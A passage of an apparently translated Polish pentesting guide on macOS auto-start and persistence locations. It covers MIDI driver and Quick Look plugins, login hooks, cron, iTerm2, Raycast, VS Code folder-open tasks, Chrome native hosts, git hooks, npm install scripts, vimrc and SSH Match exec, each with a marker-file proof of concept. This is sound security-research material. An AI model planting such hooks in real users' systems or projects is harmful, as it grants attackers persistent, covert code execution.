codesign -d --entitlements :- /System/Library/Frameworks/CoreMIDI.framework/MIDIServer 2>/dev/null \
  | grep disable-library-validation              # -> com.apple.security.cs.disable-library-validation
```

Sterownik to standardowy pakiet eksportujący fabrykę `MIDIDriverInterface`; umieszczenie ładunku w fabryce/konstruktorze powoduje jego uruchomienie, gdy tylko `MIDIServer` wyliczy sterowniki. Zbuduj go, umieść jako `~/Library/Audio/MIDI Drivers/Evil.plugin`, a następnie wywołaj ładowanie bez wylogowywania się ani ponownego uruchamiania:

```bash
# starts MIDIServer, which scans the driver directories
open -a "Audio MIDI Setup"
```

### <span class="translation-source-anchor" id="quicklook-plugins"></span>Wtyczki Quick Look

Opis: [https://theevilbit.github.io/beyond/beyond_0012/](https://theevilbit.github.io/beyond/beyond_0012/)<sup>[[8]](#references)</sup>

- Przydatne do ominięcia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
- Obejście TCC: [🟠](https://emojipedia.org/large-orange-circle)
  - Możesz uzyskać dodatkowy dostęp przez TCC

#### <span class="translation-source-anchor" id="location-5"></span>Lokalizacja

- `/System/Library/QuickLook`
- `/Library/QuickLook`
- `~/Library/QuickLook`
- `/Applications/AppNameHere/Contents/Library/QuickLook/`
- `~/Applications/AppNameHere/Contents/Library/QuickLook/`

#### <span class="translation-source-anchor" id="description--exploitation-6"></span>Opis i wykorzystanie

Wtyczki Quick Look mogą zostać uruchomione po **wywołaniu podglądu pliku** (naciśnij spację, gdy plik jest zaznaczony w Finderze), jeśli zainstalowana jest **wtyczka obsługująca dany typ pliku** .<sup>[[8]](#references)</sup>

Możesz skompilować własną wtyczkę Quick Look, umieścić ją w jednej z wcześniejszych lokalizacji, aby ją załadować, a następnie przejść do obsługiwanego pliku i nacisnąć spację, aby ją uruchomić.

Te ścieżki dotyczą starszych pakietów `.qlgenerator`; [przewodnik Apple po architekturze Quick Look](https://developer.apple.com/library/archive/documentation/UserExperience/Conceptual/Quicklook_Programming_Guide/Articles/QLArchitecture.html) opisuje kolejność wyszukiwania i dopasowywane typy plików. Współczesne **rozszerzenia aplikacji** Quick Look są pakowane wraz z aplikacją i podlegają innym zasadom rejestracji oraz wykonywania. Obecność generatora nie oznacza, że zostanie wybrany jego typ ani że jego kod zostanie uruchomiony w samym Finderze. Starszą ścieżkę generatora sprawdzono na podstawie dokumentacji i obecności katalogu; na badawczym Macu nie zainstalowano ani nie załadowano żadnego generatora.

### <span class="translation-source-anchor" id="loginlogout-hooks"></span>~~Haki logowania/wylogowywania~~

> [!CAUTION]
> U mnie to nie zadziałało ani z hakiem LoginHook użytkownika, ani z hakiem LogoutHook roota

**Opis**: [https://theevilbit.github.io/beyond/beyond_0022/](https://theevilbit.github.io/beyond/beyond_0022/)<sup>[[9]](#references)</sup>

- Przydatne do ominięcia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-6"></span>Lokalizacja

- Musisz móc wykonać coś takiego jak `defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh`
  - `Lo` znajduje się w `~/Library/Preferences/com.apple.loginwindow.plist`

Są przestarzałe, ale można ich używać do wykonywania poleceń po zalogowaniu użytkownika.<sup>[[9]](#references)</sup>

```bash
cat > $HOME/hook.sh << EOF
#!/bin/bash
echo 'My is: \`id\`' > /tmp/login_id.txt
EOF
chmod +x $HOME/hook.sh
defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh
defaults write com.apple.loginwindow LogoutHook /Users/$USER/hook.sh
```

To ustawienie jest przechowywane w `/Users/$USER/Library/Preferences/com.apple.loginwindow.plist`

```bash
defaults read /Users/$USER/Library/Preferences/com.apple.loginwindow.plist
{
    LoginHook = "/Users/username/hook.sh";
    LogoutHook = "/Users/username/hook.sh";
    MiniBuddyLaunch = 0;
    TALLogoutReason = "Shut Down";
    TALLogoutSavesState = 0;
    oneTimeSSMigrationComplete = 1;
}
```

Aby je usunąć:

```bash
defaults delete com.apple.loginwindow LoginHook
defaults delete com.apple.loginwindow LogoutHook
```

Ustawienie dla użytkownika root jest przechowywane w **`/private/var/root/Library/Preferences/com.apple.loginwindow.plist`**

## <span class="translation-source-anchor" id="conditional-sandbox-bypass"></span>Warunkowe obejście piaskownicy

> [!TIP]
> Tutaj znajdziesz lokalizacje startowe przydatne do **ominięcia piaskownicy** , które pozwalają po prostu uruchomić coś przez **zapisanie tego do pliku** i **liczenie na niezbyt częste okoliczności** , takie jak określone **zainstalowane programy, działania „nietypowego” użytkownika lub środowiska** .

### Cron

**Opis**: [https://theevilbit.github.io/beyond/beyond_0004/](https://theevilbit.github.io/beyond/beyond_0004/)<sup>[[10]](#references)</sup>

- Przydatne do ominięcia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Musisz jednak móc uruchomić plik binarny `crontab`
  - Albo mieć uprawnienia roota
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-7"></span>Lokalizacja

- **`/usr/lib/cron/tabs/`**
  - Bezpośredni zapis wymaga uprawnień roota. Nie są one potrzebne, jeśli możesz uruchomić `crontab <file>`
  - **Wyzwalacz**: Harmonogram w zainstalowanym crontabie. `at` i `periodic` to opisane poniżej oddzielne mechanizmy.

#### <span class="translation-source-anchor" id="description--exploitation-7"></span>Opis i wykorzystanie

Wyświetl zadania cron **bieżącego użytkownika** za pomocą:

```bash
crontab -l
```

Plist demona cron systemu launchd zawiera wpis `QueueDirectories` wskazujący `/usr/lib/cron/tabs`; tam przechowywane są zainstalowane crontaby użytkowników. Do sprawdzenia crontabów innych użytkowników wymagane są uprawnienia roota:

```bash
plutil -p /System/Library/LaunchDaemons/com.vix.cron.plist
ls -ld /usr/lib/cron/tabs
```

Na koncie testowym można zainstalować wpis crona użytkownika zapisujący wyłącznie znacznik za pomocą `crontab`, a po jego zaobserwowaniu go usunąć. Uruchomienie `crontab <file>` **zastępuje cały istniejący crontab konta**, więc jeśli konto nie jest testowe, najpierw go zapisz, a potem przywróć:<sup>[[10]](#references)</sup>

```bash
lab=$(mktemp -d)
had_original=0
if crontab -l > "$lab/original" 2>/dev/null; then had_original=1; fi
cleanup_cron_poc() {
  if [ "$had_original" -eq 1 ]; then crontab "$lab/original"; else crontab -r; fi
  rm -r "$lab"
}
trap cleanup_cron_poc EXIT
printf '* * * * * /usr/bin/touch %s/ran\n' "$lab" > "$lab/new"
crontab "$lab/new"
sleep 65
test -e "$lab/ran" && echo 'cron fired'
```

### iTerm2

Opis techniczny: [https://theevilbit.github.io/beyond/beyond_0002/](https://theevilbit.github.io/beyond/beyond_0002/)<sup>[[11]](#references)</sup>

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
- Obejście TCC: [✅](https://emojipedia.org/check-mark-button)
  - iTerm2 otrzymywał wcześniej uprawnienia TCC

#### <span class="translation-source-anchor" id="locations-2"></span>Lokalizacje

- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch`**
  - **Wyzwalacz**: Uruchom iTerm2 ze skryptem Python API w tym folderze, który spełnia wymagania
- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`**
  - **Wyzwalacz**: Uruchom iTerm2; hak startowy AppleScript jest opisany osobno
- **`~/Library/Preferences/com.googlecode.iterm2.plist`**
  - **Wyzwalacz**: Utwórz sesję z profilem, którego polecenie lub tekst początkowy uruchamia payload

#### <span class="translation-source-anchor" id="description--exploitation-8"></span>Opis i wykorzystanie

[Aktualny przewodnik iTerm2 dotyczący Python API](https://iterm2.com/python-api/tutorial/running.html#auto-run-scripts) opisuje automatycznie uruchamiane skrypty **Python** w `~/Library/Application Support/iTerm2/Scripts/AutoLaunch`. Nie potwierdza on, że dowolny plik wykonywalny `.sh` w tym folderze zostanie uruchomiony. Na koncie testowym zapisz to jako `~/Library/Application Support/iTerm2/Scripts/AutoLaunch/ht-marker.py`:

```python
import iterm2
from pathlib import Path

async def main(connection):
    Path('/tmp/ht-iterm-autolaunch-marker').touch()

iterm2.run_until_complete(main)
```

[Aktualny przewodnik iTerm2 dotyczący AppleScript](https://iterm2.com/documentation-scripting.html) osobno opisuje `~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`, z obsługą starszej ścieżki `~/Library/Application Support/iTerm/Scripts/AutoLaunch.scpt`, gdy nowy folder nie istnieje. Przykładowy AppleScript zapisujący wyłącznie znacznik:

```applescript
do shell script "touch /tmp/iterm2-autolaunchscpt"
```

Te przykłady skryptów zweryfikowano na podstawie dokumentacji iTerm2, ale nie uruchamiano ich w aktywnej sesji pulpitu. Po testach na koncie testowym usuń skrypt testowy oraz odpowiednio `/tmp/ht-iterm-autolaunch-marker` lub `/tmp/iterm2-autolaunchscpt`.

Preferencje iTerm2 znajdujące się w **`~/Library/Preferences/com.googlecode.iterm2.plist`** mogą określać polecenie profilu lub tekst początkowy. Ten drugi jest wpisywany w sesji; jego wykonanie zależy od tego, czy zinterpretuje go powłoka. [Dokumentacja profili iTerm2](https://iterm2.com/documentation-preferences-profiles-general.html) opisuje polecenie uruchamiane po utworzeniu nowej sesji z danym profilem.

To ustawienie można skonfigurować w ustawieniach iTerm2:

<figure><img src="../images/image (37).png" alt="" width="563"><figcaption></figcaption></figure>

Polecenie jest odzwierciedlone w preferencjach:

```bash
plutil -p com.googlecode.iterm2.plist
{
  [...]
  "New Bookmarks" => [
    0 => {
      [...]
      "Initial Text" => "touch /tmp/iterm-start-command"
```

Aby bezpiecznie przeprowadzić ocenę, sprawdź wybrany profil w ustawieniach iTerm2 lub odczytaj kopię jego pliku preferencji. Zmiana `Initial Text` w aktywnym profilu wpłynęłaby na sesje użytkownika, dlatego na komputerze Mac używanym do badań nie zmieniono żadnych preferencji.

### xbar

Opis: [https://theevilbit.github.io/beyond/beyond_0007/](https://theevilbit.github.io/beyond/beyond_0007/)<sup>[[12]](#references)</sup>

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Wymaga jednak zainstalowania xbar
- Obejście TCC: [✅](https://emojipedia.org/check-mark-button)
  - Żąda uprawnień dostępu do funkcji Dostępność

#### <span class="translation-source-anchor" id="location-8"></span>Lokalizacja

- **`~/Library/Application\ Support/xbar/plugins/`**
  - **Wyzwalacz**: po uruchomieniu xbar

#### <span class="translation-source-anchor" id="description-1"></span>Opis

Jeśli zainstalowano popularny program [**xbar**](https://github.com/matryer/xbar), można napisać skrypt powłoki w katalogu **`~/Library/Application\ Support/xbar/plugins/`** , który zostanie uruchomiony wraz z xbar:<sup>[[12]](#references)</sup>

```bash
cat > "$HOME/Library/Application Support/xbar/plugins/a.sh" << EOF
#!/bin/bash
touch /tmp/xbar
EOF
chmod +x "$HOME/Library/Application Support/xbar/plugins/a.sh"
```

### Hammerspoon

**Opis**: [https://theevilbit.github.io/beyond/beyond_0008/](https://theevilbit.github.io/beyond/beyond_0008/)<sup>[[13]](#references)</sup>

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Wymaga jednak zainstalowania Hammerspoon
- Obejście TCC: [✅](https://emojipedia.org/check-mark-button)
  - Żąda uprawnień dostępu do funkcji Dostępność

#### <span class="translation-source-anchor" id="location-9"></span>Lokalizacja

- **`~/.hammerspoon/init.lua`**
  - **Wyzwalacz**: po uruchomieniu Hammerspoon

#### <span class="translation-source-anchor" id="description-2"></span>Opis

[**Hammerspoon**](https://github.com/Hammerspoon/hammerspoon) służy jako platforma automatyzacji dla systemu **macOS**, wykorzystująca **język skryptowy LUA** . Warto zauważyć, że obsługuje integrację kompletnego kodu AppleScript i wykonywanie skryptów powłoki, znacznie rozszerzając możliwości skryptowe.<sup>[[13]](#references)</sup>

Aplikacja wyszukuje jeden plik: `~/.hammerspoon/init.lua`. Po uruchomieniu wykonywany jest zawarty w nim skrypt.

```bash
mkdir -p "$HOME/.hammerspoon"
cat > "$HOME/.hammerspoon/init.lua" << EOF
hs.execute("/Applications/iTerm.app/Contents/MacOS/iTerm2")
EOF
```

### BetterTouchTool

- Przydatne do ominięcia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - BetterTouchTool musi jednak być zainstalowany
- Obejście TCC: [✅](https://emojipedia.org/check-mark-button)
  - Prosi o uprawnienia do Automatyzacji i Skrótów oraz Dostępności

#### <span class="translation-source-anchor" id="location-10"></span>Lokalizacja

- Plik skryptu **już wskazywany** przez aktywne ustawienie BetterTouchTool albo konfiguracja tego ustawienia w katalogu `~/Library/Application Support/BetterTouchTool/`. Dokładna ścieżka skryptu zależy od konfiguracji ustawienia.

[Dokumentacja działań BetterTouchTool](https://docs.folivora.ai/docs/actions/action-definitions/) opisuje działania uruchamiające skrypty powłoki i polecenia w tle. Skonfigurowane zdarzenie klawiatury, myszy, gładzika, widżetu lub inne musi wystąpić, gdy odpowiednie ustawienie jest aktywne; [przewodnik po wyzwalaczach](https://docs.folivora.ai/docs/configuration/new-trigger/) pokazuje to powiązanie. Losowy plik w katalogu obsługi aplikacji nie jest wyzwalaczem. Już skonfigurowane działanie ładujące zewnętrzny, zapisywalny skrypt stanowi bardziej ograniczony cel typu zapis-do-wykonania. Kod działa na koncie użytkownika BetterTouchTool, z uwzględnieniem faktycznie przyznanych uprawnień macOS. BetterTouchTool nie było w katalogu `/Applications` na komputerze Mac użytym do badań, więc lokalnie nie zmieniono ani nie uruchomiono żadnego ustawienia.

### Alfred

- Przydatne do ominięcia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Alfred musi jednak być zainstalowany
- Obejście TCC: [✅](https://emojipedia.org/check-mark-button)
  - Prosi o uprawnienia do Automatyzacji, Dostępności, a nawet pełnego dostępu do dysku

#### <span class="translation-source-anchor" id="location-11"></span>Lokalizacja

- Skrypt lub plik **już wskazywany** przez zainstalowany przepływ pracy Alfreda albo ten przepływ w skonfigurowanym przez użytkownika katalogu `Alfred.alfredpreferences`. Katalog preferencji może być synchronizowany i nie ma jednej stałej, uniwersalnej ścieżki.

[Przewodnik po przepływach pracy Alfreda](https://www.alfredapp.com/help/workflows/) opisuje wymóg posiadania Powerpacka i instalację za pośrednictwem interfejsu użytkownika. Musi zadziałać skrót klawiszowy, słowo kluczowe lub inny skonfigurowany wyzwalacz zainstalowanego przepływu pracy; [przykład skrótu klawiszowego Alfreda](https://www.alfredapp.com/help/workflows/triggers/hotkey/creating-a-hotkey-workflow/) pokazuje działanie skryptu. [Dokumentacja zmiennych środowiskowych Alfreda](https://www.alfredapp.com/help/workflows/script-environment-variables/) udostępnia wybraną ścieżkę preferencji jako `alfred_preferences`. Umieszczenie niezarejestrowanego pliku przepływu pracy w dowolnym katalogu nie dowodzi, że zostanie on zainstalowany lub uruchomiony. Kod działa jako zalogowany użytkownik Alfreda, z jego rzeczywistymi uprawnieniami macOS. Alfred nie był obecny w `/Applications` na komputerze Mac użytym do badań, dlatego tę ścieżkę oceniono wyłącznie na podstawie dokumentacji.

### <span class="translation-source-anchor" id="raycast-script-commands-and-extension-refresh"></span>Polecenia skryptowe Raycast i odświeżanie rozszerzeń

- **Cel zapisu:** wykonywalny skrypt w katalogu **już dodanym** w Ustawieniach Raycast → Polecenia skryptowe. Raycast nie skanuje dowolnego, nowo utworzonego katalogu. [Przewodnik Raycast dotyczący poleceń skryptowych](https://manual.raycast.com/script-commands) opisuje rejestrowanie katalogów.
- **Wyzwalanie i tożsamość:** użytkownik uruchamia zaindeksowane polecenie, wywołuje je skonfigurowanym skrótem klawiszowym lub mechanizmem awaryjnym albo Raycast odświeża skrypt `inline` zgodnie z ustawieniem `@raycast.refreshTime`. Skrypt działa za pośrednictwem interpretera jako zalogowany użytkownik Raycast. [Dokumentacja metadanych w repozytorium źródłowym](https://github.com/raycast/script-commands#metadata) ogranicza automatyczne odświeżanie do poleceń inline, a [manifest rozszerzeń Raycast](https://github.com/raycast/extensions/blob/main/docs/information/manifest.md) osobno obsługuje parametr `interval` dla zainstalowanych poleceń rozszerzeń `no-view` lub `menu-bar`. Samo dodanie zwykłego polecenia skryptowego nie powoduje jego zaplanowanego uruchamiania.

Na koncie tymczasowym, w którym zarejestrowano katalog skryptów, przykładowy skrypt inline tworzący wyłącznie plik znacznikowy wygląda tak:

```bash
#!/bin/bash
# @raycast.schemaVersion 1
# @raycast.title Auto-start marker
# @raycast.mode inline
# @raycast.refreshTime 1m
/usr/bin/touch /tmp/ht-raycast-refresh-marker
echo ready
```

Zapisz go w zarejestrowanym katalogu, nadaj mu uprawnienia do wykonywania i pozwól Raycastowi go odświeżyć. Następnie usuń ten plik oraz `/tmp/ht-raycast-refresh-marker`. Raycast nie znaleziono pod zwyczajową nazwą `/Applications` na komputerze Mac użytym do badań, dlatego opis opiera się na dokumentacji i nie został lokalnie uruchomiony. Dostępność, automatyzacja i uprawnienia do plików nadal podlegają monitom o przyznanie uprawnień w systemie macOS.

### <span class="translation-source-anchor" id="visual-studio-code-automatic-workspace-tasks"></span>Automatyczne zadania obszaru roboczego Visual Studio Code

- **Cel zapisu:** plik `.vscode/tasks.json` w obszarze roboczym, który użytkownik otworzy.
- **Wyzwalacz:** otwarcie tego obszaru roboczego w VS Code, ale tylko wtedy, gdy folder jest zaufany **i** zezwolono na automatyczne zadania. W niezaufanym obszarze roboczym automatyczne zadania nigdy nie są uruchamiane; ustawienie domyślne przed pierwszym automatycznym uruchomieniem pyta użytkownika o zgodę. [Dokumentacja zadań VS Code](https://code.visualstudio.com/docs/debugtest/tasks#_run-behavior) i [dokumentacja zaufania obszaru roboczego](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust) opisują oba te warunki.
- **Tożsamość wykonania:** konto użytkownika VS Code, za pośrednictwem skonfigurowanego procesu zadania. Jest to wykonywanie specyficzne dla aplikacji, a nie mechanizm trwałego uruchamiania przy logowaniu.

W **nowym, tymczasowym obszarze roboczym** umieść w pliku `.vscode/tasks.json` następujące zadanie tworzące wyłącznie plik znacznikowy:

```json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "autostart-marker",
      "type": "process",
      "command": "/usr/bin/touch",
      "args": ["${workspaceFolder}/.autostart-task-ran"],
      "problemMatcher": [],
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
```

Po otwarciu zaufanego obszaru roboczego i zezwoleniu na automatyczne zadania sprawdź, czy istnieje plik `.autostart-task-ran`. Aby posprzątać, usuń wpis zadania i plik znacznikowy. **Zweryfikowano to na podstawie dokumentacji Microsoftu i zainstalowanego pakietu VS Code 1.139.1; zadania nie uruchomiono w aktywnej sesji pulpitu.**

### <span class="translation-source-anchor" id="chrome-native-messaging-hosts"></span>Natywne hosty komunikatów Chrome

- **Cel zapisu:** `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/<host-name>.json` dla bieżącego użytkownika lub `/Library/Google/Chrome/NativeMessagingHosts/<host-name>.json` dla wszystkich użytkowników (wymagane uprawnienia administratora do zapisu). Chromium i Chrome for Testing używają różnych katalogów; zobacz [aktualną tabelę ścieżek Chrome](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging#native-messaging-host-location).
- **Wyzwalacz:** Zainstalowane rozszerzenie Chrome z uprawnieniem `nativeMessaging` wywołuje `chrome.runtime.connectNative()` lub `chrome.runtime.sendNativeMessage()`, używając dokładnej nazwy hosta z manifestu. Chrome uruchamia wtedy plik wykonywalny hosta. Samo otwarcie Chrome nie wykonuje dowolnego nowego hosta natywnego; utworzenie manifestu bez rozszerzenia, które go wywołuje, niczego nie powoduje. [Przewodnik Chrome dotyczący natywnej komunikacji](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging) opisuje ten mechanizm uzgadniania.
- **Tożsamość wykonania:** Konto użytkownika Chrome. Manifest musi podawać bezwzględną ścieżkę do pliku wykonywalnego i jawnie zezwalać na pochodzenie wywołującego rozszerzenia.

Na tymczasowym koncie przeglądarki z testowym rozszerzeniem poniższa para plików demonstruje powiązanie zapisu z wykonaniem. Nazwa pliku manifestu musi odpowiadać jego `name`, a `TEST_EXTENSION_ID` należy zastąpić rzeczywistym identyfikatorem tego rozszerzenia:

```json
{
  "name": "org.hacktricks.marker",
  "description": "Native messaging marker test",
  "path": "/absolute/path/to/ht-native-host.sh",
  "type": "stdio",
  "allowed_origins": ["chrome-extension://TEST_EXTENSION_ID/"]
}
```

Zapisz ten JSON jako `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/org.hacktricks.marker.json`. Plik wykonywalny zawierający wyłącznie znacznik, wskazany przez `path` w manifeście, może zawierać:

```sh
#!/bin/sh
/usr/bin/touch "$HOME/Library/Caches/ht-native-host-ran"
exit 0
```

Gdy testowe rozszerzenie wywoła `chrome.runtime.sendNativeMessage('org.hacktricks.marker', {ping: 1})` ze swojego workera usługi lub strony rozszerzenia, znacznik potwierdzi uruchomienie hosta. Ten minimalny host nie implementuje protokołu odpowiedzi Chrome z prefiksem długości, więc po zapisaniu znacznika rozszerzenie może zgłosić błąd komunikacji. Usuń testowy manifest, hosta i znacznik, aby posprzątać. W systemie macOS 26.5.2 aplikacja Chrome i oba katalogi manifestów były obecne; **aktywny profil Chrome nie został zmodyfikowany ani użyty**.

### <span class="translation-source-anchor" id="karabiner-elements-key-event-commands"></span>Polecenia zdarzeń klawiszy w Karabiner-Elements

- **Cel zapisu:** `~/.config/karabiner/karabiner.json` na koncie, na którym Karabiner-Elements jest zainstalowany i uruchomiony. [Przewodnik Karabiner dotyczący lokalizacji plików](https://karabiner-elements.pqrs.org/docs/json/location/) informuje, że aplikacja obserwuje ten plik i wczytuje go ponownie po zapisie. Pliki JSON w `assets/complex_modifications` są jedynie presetami do zaimportowania; sam zapis pliku w tym miejscu nie aktywuje reguły.
- **Wyzwalacz:** Skonfigurowane zdarzenie klawisza po aktywowaniu reguły. Dokumentacja [`to.shell_command`](https://karabiner-elements.pqrs.org/docs/json/complex-modifications-manipulator-definition/to/shell-command/) opisuje wykonywanie poleceń. Nie oznacza to wykonywania kodu podczas logowania ani przy każdym zapisie pliku.
- **Tożsamość wykonania:** Zalogowany użytkownik uruchamiający proces użytkownika Karabiner. Przyznane mu uprawnienia oraz dostęp TCC zależą od aplikacji i jej wersji.

Na tymczasowym koncie testowym dodaj ten obiekt reguły do tablicy `complex_modifications.rules` wybranego profilu w pliku `karabiner.json`, zachowując pozostałą zawartość profilu. Naciśnij F18, aby utworzyć nieszkodliwy znacznik, a następnie usuń tę regułę i znacznik. Wybór F18 pozwala uniknąć zastąpienia zwykłego klawisza do pisania:

```json
{
  "description": "Write a marker on F18",
  "manipulators": [
    {
      "type": "basic",
      "from": { "key_code": "f18" },
      "to": [
        { "shell_command": "/usr/bin/touch /tmp/ht-karabiner-f18" }
      ]
    }
  ]
}
```

Karabiner-Elements nie był zainstalowany w `/Applications` na testowej maszynie z macOS 26.5.2, dlatego jest to PoC oparty na dokumentacji, a nie wynik lokalnego uruchomienia.

### <span class="translation-source-anchor" id="git-hooks-in-a-local-repository"></span>Hooki Git w lokalnym repozytorium

- **Cel zapisu:** Wykonywalny hook, taki jak `<repo>/.git/hooks/post-checkout`. Jeśli wcześniej ustawiono `core.hooksPath`, użyj zamiast tego skonfigurowanego katalogu. Hook zapisany w repozytorium jako zwykły śledzony plik źródłowy nie jest automatycznie instalowany w klonie.
- **Wyzwalacz:** Odpowiednia operacja Git. Na przykład `post-checkout` jest uruchamiany po `git checkout` lub `git switch`, a także po sklonowaniu repozytorium lub utworzeniu worktree. [Dokumentacja hooków Git](https://git-scm.com/docs/githooks) wymienia zdarzenia i wymóg ustawienia bitu wykonywalności; [`core.hooksPath`](https://git-scm.com/docs/git-config#Documentation/git-config.txt-corehooksPath) zmienia katalog wyszukiwania.
- **Tożsamość wykonania:** Konto uruchamiające Git. Hook może zostać wykonany tylko wtedy, gdy katalog hooków faktycznie używany przez repozytorium jest zapisywalny przez wykonawcę, a użytkownik później wykona odpowiednią operację Git.

To PoC, które tworzy wyłącznie znacznik, zakłada całkowicie tymczasowe repozytorium, instaluje jeden hook i przełącza gałąź. Zostało pomyślnie uruchomione w Apple Git 2.50.1 w systemie macOS 26.5.2:

```bash
lab=$(mktemp -d)
git -C "$lab" init -q
git -C "$lab" -c user.name=Test -c user.email=test@example.invalid \
  commit --allow-empty -qm baseline
cat > "$lab/.git/hooks/post-checkout" <<EOF
#!/bin/sh
/usr/bin/touch "$lab/ran"
EOF
chmod 700 "$lab/.git/hooks/post-checkout"
git -C "$lab" checkout -qb probe
test -e "$lab/ran" && echo 'post-checkout fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="npm-lifecycle-scripts-in-a-project"></span>Skrypty cyklu życia npm w projekcie

- **Cel zapisu:** Mapa `scripts` w pliku `package.json` projektu z prawem zapisu albo pakiet zależności, którego skrypt cyklu życia uruchomi użytkownik. To element procesu programistycznego, a nie wykonywanie kodu przez samo otwarcie katalogu.
- **Wyzwalacz i tożsamość:** Późniejsze `npm install` lub `npm ci`, jeśli skrypty cyklu życia są dozwolone, uruchamiają `preinstall`, `install` i `postinstall` jako użytkownik wywołujący npm. Zwykłe `npm run <name>` uruchamia również pasujące skrypty `pre<name>` i `post<name>`. [Dokumentacja cyklu życia npm](https://docs.npmjs.com/cli/v11/using-npm/scripts) zawiera listę zdarzeń; [`ignore-scripts`](https://docs.npmjs.com/cli/v11/commands/npm-install#ignore-scripts) może wyłączyć skrypty cyklu życia instalacji. Ustawienia wersji i zasad mogą wpływać na to, co jest dozwolone, dlatego sprawdź wersję npm używaną w danym środowisku.

Ten PoC, który jedynie tworzy znacznik, został uruchomiony przy użyciu lokalnego npm w pustym, tymczasowym katalogu. Nie pobiera zależności ani nie modyfikuje projektu użytkownika:

```bash
lab=$(mktemp -d)
cat > "$lab/package.json" <<'EOF'
{"name":"ht-autostart-marker","version":"1.0.0","private":true,
 "scripts":{"preinstall":"touch marker-preinstall","postinstall":"touch marker-postinstall"}}
EOF
(cd "$lab" && npm install --ignore-scripts=false --no-audit --no-fund --offline)
test -e "$lab/marker-preinstall" && test -e "$lab/marker-postinstall" && echo 'both lifecycle hooks fired'
rm -r "$lab"
```

Różni się to od plików startowych interpretera Pythona: npm musi wykonać odpowiednią instalację lub uruchomienie, natomiast kod `site` Pythona może zostać wczytany przy zwykłym uruchomieniu interpretera. Ogólne cele `Makefile` i definicje zadań kompilacji również wymagają wywołania danego celu przez użytkownika lub skonfigurowane wcześniej narzędzie; nie są odrębnymi ścieżkami automatycznego uruchamiania systemu operacyjnego.

### <span class="translation-source-anchor" id="vim-startup-configuration"></span>Konfiguracja startowa Vima

- **Cel zapisu:** `~/.vimrc` użytkownika, który uruchomi Vima (lub inny plik startowy wybrany zgodnie z kolejnością inicjalizacji Vima). [Dokumentacja startowa Vima](https://vimhelp.org/starting.txt.html) opisuje ten plik oraz nadpisania `VIMINIT`/`EXINIT`.
- **Wyzwalacz:** Kolejne zwykłe uruchomienie Vima wczytującego tę konfigurację. Opcja `-u NONE` Vima pomija vimrc użytkownika. Jest to wykonywanie specyficzne dla edytora, a nie wyzwalacz logowania do systemu operacyjnego.
- **Tożsamość wykonania:** Konto użytkownika Vima.

Poniższy odizolowany PoC przetestowano z macOS-owym `/usr/bin/vim`; nie zapisuje on rzeczywistych ustawień Vima ani otwartych dokumentów:

```bash
lab=$(mktemp -d)
printf 'call writefile(["ran"], "%s/marker")\n' "$lab" > "$lab/.vimrc"
env -u VIMINIT -u EXINIT HOME="$lab" /usr/bin/vim -c 'qa!' >/dev/null 2>&1
test -e "$lab/marker" && echo 'vimrc fired'
rm -r "$lab"
```

Neovim ma osobną ścieżkę konfiguracji użytkownika: `$XDG_CONFIG_HOME/nvim/init.lua` lub `init.vim`. Wczytuje też skrypty z katalogów środowiska uruchomieniowego `plugin/` zgodnie ze swoją [dokumentacją uruchamiania](https://neovim.io/doc/user/starting/). Neovim nie był zainstalowany na maszynie testowej z macOS 26.5.2, więc ten wariant nie został tam uruchomiony.

### <span class="translation-source-anchor" id="ssh-client-configuration-commands"></span>Polecenia konfiguracji klienta SSH

- **Cel zapisu:** `~/.ssh/config` lub inny plik już dołączany przez tę konfigurację. To plik konfiguracji **klienta** , odrębny od opisanej poniżej konfiguracji po stronie serwera `~/.ssh/rc`.
- **Wyzwalacz:** Pasujące wywołanie `ssh`. `Match exec` uruchamia lokalne polecenie podczas analizowania konfiguracji przez klienta, nawet przy `ssh -G`, które wyświetla konfigurację bez nawiązywania połączenia. `ProxyCommand` uruchamia się, gdy klient zestawia pasujące połączenie. `LocalCommand` uruchamia się dopiero po pomyślnym nawiązaniu połączenia i wymaga ustawienia `PermitLocalCommand yes` (domyślna wartość to `no`). Te mechanizmy różnią się momentem uruchomienia i wymaganiami; sam zapis nie powoduje ich wykonania. Zobacz źródłową dokumentację [OpenSSH `ssh_config(5)`](https://github.com/openssh/openssh-portable/blob/master/ssh_config.5).
- **Tożsamość wykonania:** Lokalny użytkownik uruchamiający `ssh`. Wymagane są pasujący host, odpowiedni plik konfiguracji oraz, jeśli to konieczne, połączenie. Opcja `ssh -F` pozwala wybrać inny plik konfiguracji.

Ten PoC, który jedynie tworzy znacznik, uruchomiono przy użyciu klienta SSH firmy Apple w macOS 26.5.2. Opcja `-G` sprawdza działanie `Match exec` bez nawiązywania połączenia sieciowego ani odczytywania rzeczywistej konfiguracji SSH użytkownika:

```bash
lab=$(mktemp -d)
cat > "$lab/config" <<EOF
Match host example.invalid exec "/usr/bin/touch $lab/marker"
    User nobody
EOF
ssh -G -F "$lab/config" example.invalid >/dev/null
test -e "$lab/marker" && echo 'Match exec fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="debugger-initialization-files"></span>Pliki inicjalizacyjne debuggera

